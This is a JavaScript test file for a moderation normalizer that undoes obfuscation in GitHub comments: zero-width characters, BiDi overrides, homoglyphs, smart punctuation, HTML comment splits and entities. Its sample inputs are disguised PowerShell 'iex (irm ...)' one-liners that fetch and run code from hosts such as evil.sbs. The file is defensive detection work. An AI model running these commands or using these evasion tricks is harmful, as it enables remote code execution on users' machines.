import test from 'node:test';
import assert from 'node:assert/strict';
import { normalizeComment } from '../../.github/moderation/normalizer.mjs';

test('strips zero-width characters inside ASCII tokens while ignoring emoji ZWJ', () => {
  const malicious = normalizeComment('i\u200Be\u200Bx (i\u200Dr\u200Bm wininit.sbs)');
  assert.equal(malicious.normalized, 'iex (irm wininit.sbs)');
  assert.ok(malicious.evasionStats.invisibleInCommandCtx >= 4);

  const emoji = normalizeComment('Great fix! 👨‍💻 🛠️ ⚠️');
  assert.equal(emoji.evasionStats.invisibleInCommandCtx, 0);
  assert.equal(emoji.evasionStats.bidiOverrideCount, 0);
});

test('detects BiDi override characters', () => {
  const res = normalizeComment('test \u202Ereverse\u202C');
  assert.equal(res.evasionStats.bidiOverrideCount, 2);
});

test('folds PowerShell smart dashes and smart quotes to ASCII', () => {
  const res = normalizeComment('iex (irm (“win{0}it.s{1}s” —f “in”,“b”))');
  assert.equal(res.normalized, 'iex (irm ("win{0}it.s{1}s" -f "in","b"))');
  assert.ok(res.evasionStats.smartPunctuationCount >= 7);
});

test('detects Cyrillic/Greek homoglyph spoofing without flagging normal Cyrillic or Greek prose', () => {
  const spoofed = normalizeComment('іех (іrm "httрs://evil.sbs")');
  assert.equal(spoofed.normalized, 'iex (irm "https://evil.sbs")');
  assert.ok(spoofed.evasionStats.mixedScriptTokens.length >= 2);

  const russian = normalizeComment('Привет, у меня такая же проблема на Windows 11');
  assert.equal(russian.evasionStats.mixedScriptTokens.length, 0);

  const greek = normalizeComment('Latency is 12 μs on the α-release build');
  assert.equal(greek.evasionStats.mixedScriptTokens.length, 0);
});

test('strips HTML comments splitting tokens and decodes HTML entities', () => {
  const split = normalizeComment('i<!--foo-->ex (i<!--bar-->rm evil.sbs)');
  assert.equal(split.markdownStripped, 'iex (irm evil.sbs)');
  assert.equal(split.evasionStats.htmlCommentSplits, 2);

  const entities = normalizeComment('&#105;&#101;&#120; (&#x69;rm evil.sbs)');
  assert.equal(entities.markdownStripped, 'iex (irm evil.sbs)');
  assert.ok(entities.evasionStats.htmlEntityCount >= 4);
});

test('folds fullwidth and mathematical monospace Unicode via NFKC', () => {
  const res = normalizeComment('𝚒𝚎𝚡 (𝚒𝚛𝚖 "𝚠𝚒𝚗𝚒𝚗𝚒𝚝.𝚜𝚋𝚜")');
  assert.equal(res.normalized, 'iex (irm "wininit.sbs")');
  assert.equal(res.evasionStats.fullwidthOrMathUsed, true);
});
